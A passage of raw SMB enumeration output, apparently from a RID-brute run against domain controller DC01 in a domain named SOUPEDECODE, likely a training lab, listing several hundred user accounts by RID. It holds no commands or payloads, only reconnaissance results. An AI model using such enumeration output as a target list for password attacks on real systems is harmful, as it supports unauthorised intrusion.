SMB         10.201.15.38    445    DC01             1634: SOUPEDECODE\tvincent539 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1635: SOUPEDECODE\ucharlie540 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1636: SOUPEDECODE\xzach541 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1637: SOUPEDECODE\ayusuf542 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1638: SOUPEDECODE\oxander543 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1639: SOUPEDECODE\vnina544 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1640: SOUPEDECODE\gnina545 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1641: SOUPEDECODE\smegan546 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1642: SOUPEDECODE\vvincent547 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1643: SOUPEDECODE\ycharlie548 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1644: SOUPEDECODE\rxander549 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1645: SOUPEDECODE\nkate550 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1646: SOUPEDECODE\fharper551 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1647: SOUPEDECODE\rhelen552 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1648: SOUPEDECODE\risaac554 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1649: SOUPEDECODE\yhelen555 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1650: SOUPEDECODE\wcody556 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1651: SOUPEDECODE\jvictor557 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1652: SOUPEDECODE\liris558 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1653: SOUPEDECODE\lkylie560 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1654: SOUPEDECODE\uadam561 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1655: SOUPEDECODE\bdavid562 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1656: SOUPEDECODE\gkate563 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1657: SOUPEDECODE\zwillow565 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1658: SOUPEDECODE\hursula566 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1659: SOUPEDECODE\beva567 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1660: SOUPEDECODE\nyara568 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1661: SOUPEDECODE\holiver569 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1662: SOUPEDECODE\xnina570 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1663: SOUPEDECODE\hcolin571 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1664: SOUPEDECODE\fquinton572 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1665: SOUPEDECODE\ziris573 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1666: SOUPEDECODE\bpenny574 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1667: SOUPEDECODE\ncolin575 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1668: SOUPEDECODE\tjack576 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1669: SOUPEDECODE\ilila577 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1670: SOUPEDECODE\vbeth578 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1671: SOUPEDECODE\nrachel579 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1672: SOUPEDECODE\cdelia580 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1673: SOUPEDECODE\dkate581 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1674: SOUPEDECODE\ipeter582 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1675: SOUPEDECODE\tquinn584 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1676: SOUPEDECODE\thenry585 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1677: SOUPEDECODE\emegan586 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1678: SOUPEDECODE\dfaith587 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1679: SOUPEDECODE\frose588 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1680: SOUPEDECODE\aaaron589 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1681: SOUPEDECODE\gxenia590 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1682: SOUPEDECODE\yisaac591 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1683: SOUPEDECODE\fhenry592 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1684: SOUPEDECODE\xcarl593 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1685: SOUPEDECODE\gkate594 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1686: SOUPEDECODE\gaiden595 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1687: SOUPEDECODE\efaith596 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1688: SOUPEDECODE\uethan597 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1689: SOUPEDECODE\ofelix598 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1690: SOUPEDECODE\smona599 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1691: SOUPEDECODE\zgrace600 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1692: SOUPEDECODE\cjake601 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1693: SOUPEDECODE\qnina602 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1694: SOUPEDECODE\faaron603 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1695: SOUPEDECODE\weli604 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1696: SOUPEDECODE\jquinn605 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1697: SOUPEDECODE\fharper606 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1698: SOUPEDECODE\uiris607 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1699: SOUPEDECODE\dquinn608 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1700: SOUPEDECODE\ocody609 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1701: SOUPEDECODE\bkevin611 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1702: SOUPEDECODE\gpeter612 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1703: SOUPEDECODE\ukaren613 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1704: SOUPEDECODE\yzane614 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1705: SOUPEDECODE\zeva615 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1706: SOUPEDECODE\dpeter616 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1707: SOUPEDECODE\pivy617 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1708: SOUPEDECODE\ocarl618 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1709: SOUPEDECODE\yyara619 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1710: SOUPEDECODE\pzane620 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1711: SOUPEDECODE\lxander621 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1712: SOUPEDECODE\vpeter622 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1713: SOUPEDECODE\vpaul623 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1714: SOUPEDECODE\squincy624 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1715: SOUPEDECODE\ddiana625 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1716: SOUPEDECODE\buma626 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1717: SOUPEDECODE\bzach627 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1718: SOUPEDECODE\eyusuf628 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1719: SOUPEDECODE\zjake629 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1720: SOUPEDECODE\tbella630 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1721: SOUPEDECODE\pviolet631 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1722: SOUPEDECODE\galice632 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1723: SOUPEDECODE\mjack633 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1724: SOUPEDECODE\scharlie634 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1725: SOUPEDECODE\rkylie635 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1726: SOUPEDECODE\uaaron636 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1727: SOUPEDECODE\ileo637 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1728: SOUPEDECODE\stom638 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1729: SOUPEDECODE\jtara639 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1730: SOUPEDECODE\vreed640 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1731: SOUPEDECODE\uopal641 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1732: SOUPEDECODE\ecolin642 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1733: SOUPEDECODE\oreed644 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1734: SOUPEDECODE\pbeth645 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1735: SOUPEDECODE\kpaula646 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1736: SOUPEDECODE\nisaac647 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1737: SOUPEDECODE\vfrank648 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1738: SOUPEDECODE\stara649 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1739: SOUPEDECODE\jcharlie650 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1740: SOUPEDECODE\jaiden651 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1741: SOUPEDECODE\cvincent652 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1742: SOUPEDECODE\vkate653 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1743: SOUPEDECODE\madam654 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1744: SOUPEDECODE\vrita655 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1745: SOUPEDECODE\ajudy656 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1746: SOUPEDECODE\nxenia658 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1747: SOUPEDECODE\ssophie660 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1748: SOUPEDECODE\avera661 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1749: SOUPEDECODE\ukaren662 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1750: SOUPEDECODE\cmona664 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1751: SOUPEDECODE\byusuf665 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1752: SOUPEDECODE\jmike666 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1753: SOUPEDECODE\qdiana667 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1754: SOUPEDECODE\cgavin668 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1755: SOUPEDECODE\lpeter669 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1756: SOUPEDECODE\iyvonne670 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1757: SOUPEDECODE\teva671 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1758: SOUPEDECODE\leva672 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1759: SOUPEDECODE\osam673 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1760: SOUPEDECODE\neli674 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1761: SOUPEDECODE\kjake675 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1762: SOUPEDECODE\iivy676 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1763: SOUPEDECODE\pzara677 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1764: SOUPEDECODE\isophie679 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1765: SOUPEDECODE\qpaula680 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1766: SOUPEDECODE\xsteve681 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1767: SOUPEDECODE\djudy682 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1768: SOUPEDECODE\freed683 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1769: SOUPEDECODE\cdiana684 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1770: SOUPEDECODE\kgloria685 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1771: SOUPEDECODE\opaul686 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1772: SOUPEDECODE\gursula687 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1773: SOUPEDECODE\nkaren688 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1774: SOUPEDECODE\gfaith689 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1775: SOUPEDECODE\rwillow690 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1776: SOUPEDECODE\kiris691 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1777: SOUPEDECODE\kpaul692 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1778: SOUPEDECODE\aquinn693 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1779: SOUPEDECODE\xvictor695 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1780: SOUPEDECODE\bivy696 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1781: SOUPEDECODE\mrachel697 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1782: SOUPEDECODE\ngloria698 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1783: SOUPEDECODE\kfelix699 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1784: SOUPEDECODE\ziris700 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1785: SOUPEDECODE\aadam701 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1786: SOUPEDECODE\xaaron702 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1787: SOUPEDECODE\ygloria703 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1788: SOUPEDECODE\txander704 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1789: SOUPEDECODE\oviolet705 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1790: SOUPEDECODE\eyusuf706 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1791: SOUPEDECODE\kaiden707 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1792: SOUPEDECODE\kmona708 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1793: SOUPEDECODE\qkylie709 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1794: SOUPEDECODE\hfrank710 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1795: SOUPEDECODE\wtara711 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1796: SOUPEDECODE\rursula712 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1797: SOUPEDECODE\qhelen713 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1798: SOUPEDECODE\goliver714 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1799: SOUPEDECODE\kuma715 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1800: SOUPEDECODE\haiden716 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1801: SOUPEDECODE\ysteve718 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1802: SOUPEDECODE\yolivia719 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1803: SOUPEDECODE\ebob720 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1804: SOUPEDECODE\nlila721 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1805: SOUPEDECODE\saaron722 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1806: SOUPEDECODE\eolivia723 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1807: SOUPEDECODE\inina724 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1808: SOUPEDECODE\ntracy725 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1809: SOUPEDECODE\ukylie726 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1810: SOUPEDECODE\llaura727 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1811: SOUPEDECODE\ioliver728 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1812: SOUPEDECODE\cgrace729 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1813: SOUPEDECODE\sisaac730 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1814: SOUPEDECODE\rmona731 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1815: SOUPEDECODE\copal732 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1816: SOUPEDECODE\hhelen733 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1817: SOUPEDECODE\izach734 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1818: SOUPEDECODE\gwyatt735 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1819: SOUPEDECODE\ualice736 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1820: SOUPEDECODE\eivy737 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1821: SOUPEDECODE\ygeorge738 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1822: SOUPEDECODE\hnora739 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1823: SOUPEDECODE\sursula740 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1824: SOUPEDECODE\ahelen741 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1825: SOUPEDECODE\mfaith742 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1826: SOUPEDECODE\twyatt743 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1827: SOUPEDECODE\bulysses744 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1828: SOUPEDECODE\opaul745 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1829: SOUPEDECODE\zyara746 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1830: SOUPEDECODE\apaul747 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1831: SOUPEDECODE\xtara748 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1832: SOUPEDECODE\ncarl749 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1833: SOUPEDECODE\hmike750 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1834: SOUPEDECODE\rhannah751 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1835: SOUPEDECODE\seva752 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1836: SOUPEDECODE\arita753 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1837: SOUPEDECODE\pgrace754 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1838: SOUPEDECODE\nxander757 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1839: SOUPEDECODE\gnora758 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1840: SOUPEDECODE\meric759 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1841: SOUPEDECODE\bsophie760 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1842: SOUPEDECODE\vquincy761 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1843: SOUPEDECODE\epaula762 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1844: SOUPEDECODE\xgavin763 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1845: SOUPEDECODE\vdiana764 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1846: SOUPEDECODE\wjake766 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1847: SOUPEDECODE\quna767 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1848: SOUPEDECODE\mpaula768 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1849: SOUPEDECODE\nkevin769 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1850: SOUPEDECODE\teli770 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1851: SOUPEDECODE\ahenry771 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1852: SOUPEDECODE\oharper772 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1853: SOUPEDECODE\muma773 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1854: SOUPEDECODE\baiden774 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1855: SOUPEDECODE\omegan775 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1856: SOUPEDECODE\ytom777 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1857: SOUPEDECODE\qyvonne778 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1858: SOUPEDECODE\hyusuf779 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1859: SOUPEDECODE\wpaul780 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1860: SOUPEDECODE\rliam781 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1861: SOUPEDECODE\qmike782 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1862: SOUPEDECODE\qtara783 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1863: SOUPEDECODE\abianca784 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1864: SOUPEDECODE\jyara785 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1865: SOUPEDECODE\xnora786 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1866: SOUPEDECODE\wisaac787 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1867: SOUPEDECODE\ialice788 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1868: SOUPEDECODE\fjake789 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1869: SOUPEDECODE\pnina790 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1870: SOUPEDECODE\icharlie791 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1871: SOUPEDECODE\yzach792 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1872: SOUPEDECODE\ubianca793 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1873: SOUPEDECODE\ihannah794 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1874: SOUPEDECODE\vopal795 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1875: SOUPEDECODE\dxander796 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1876: SOUPEDECODE\lgavin797 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1877: SOUPEDECODE\wsam799 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1878: SOUPEDECODE\hxenia800 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1879: SOUPEDECODE\qwyatt801 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1880: SOUPEDECODE\jreed802 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1881: SOUPEDECODE\ktina803 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1882: SOUPEDECODE\msophie804 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1883: SOUPEDECODE\gdaisy805 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1884: SOUPEDECODE\fpaul806 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1885: SOUPEDECODE\guna807 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1886: SOUPEDECODE\eisaac808 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1887: SOUPEDECODE\rtom809 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1888: SOUPEDECODE\anina810 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1889: SOUPEDECODE\nivy811 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1890: SOUPEDECODE\yyvonne812 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1891: SOUPEDECODE\uxander813 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1892: SOUPEDECODE\tmegan814 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1893: SOUPEDECODE\ipaula815 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1894: SOUPEDECODE\ydiana816 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1895: SOUPEDECODE\owendy817 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1896: SOUPEDECODE\ddiana819 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1897: SOUPEDECODE\xopal820 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1898: SOUPEDECODE\qyusuf821 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1899: SOUPEDECODE\kfaith822 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1900: SOUPEDECODE\qrachel823 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1901: SOUPEDECODE\djohn824 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1902: SOUPEDECODE\gwendy825 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1903: SOUPEDECODE\ljohn826 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1904: SOUPEDECODE\uulysses827 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1905: SOUPEDECODE\ngloria828 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1906: SOUPEDECODE\wdelia829 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1907: SOUPEDECODE\ograce830 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1908: SOUPEDECODE\rnathan832 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1909: SOUPEDECODE\isteve833 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1910: SOUPEDECODE\kadam834 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1911: SOUPEDECODE\keric835 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1912: SOUPEDECODE\yrachel836 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1913: SOUPEDECODE\gtina837 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1914: SOUPEDECODE\gbob839 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1915: SOUPEDECODE\zquinton840 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1916: SOUPEDECODE\ndavid841 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1917: SOUPEDECODE\ipaul842 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1918: SOUPEDECODE\zlaura843 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1919: SOUPEDECODE\claura844 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1920: SOUPEDECODE\afiona845 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1921: SOUPEDECODE\qcharlie846 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1922: SOUPEDECODE\vliam847 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1923: SOUPEDECODE\gopal849 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1924: SOUPEDECODE\lwyatt850 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1925: SOUPEDECODE\wfaith851 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1926: SOUPEDECODE\qyara852 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1927: SOUPEDECODE\rolivia853 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1928: SOUPEDECODE\mbob854 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1929: SOUPEDECODE\iwendy855 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1930: SOUPEDECODE\nvera856 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1931: SOUPEDECODE\faiden857 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1932: SOUPEDECODE\keva858 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1933: SOUPEDECODE\osteve859 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1934: SOUPEDECODE\oyvonne860 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1935: SOUPEDECODE\tdaisy861 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1936: SOUPEDECODE\lcharlie862 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1937: SOUPEDECODE\dcody863 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1938: SOUPEDECODE\ijack864 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1939: SOUPEDECODE\qfaith865 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1940: SOUPEDECODE\rsam866 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1941: SOUPEDECODE\tvictor867 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1942: SOUPEDECODE\duma868 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1943: SOUPEDECODE\hopal869 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1944: SOUPEDECODE\gisaac870 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1945: SOUPEDECODE\peli871 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1946: SOUPEDECODE\ieva872 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1947: SOUPEDECODE\omegan874 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1948: SOUPEDECODE\hbeth875 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1949: SOUPEDECODE\plaura876 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1950: SOUPEDECODE\bkate877 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1951: SOUPEDECODE\gsophie879 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1952: SOUPEDECODE\moscar880 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1953: SOUPEDECODE\kbeth881 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1954: SOUPEDECODE\zmegan882 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1955: SOUPEDECODE\dgloria883 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1956: SOUPEDECODE\kzara884 (SidTypeUser)
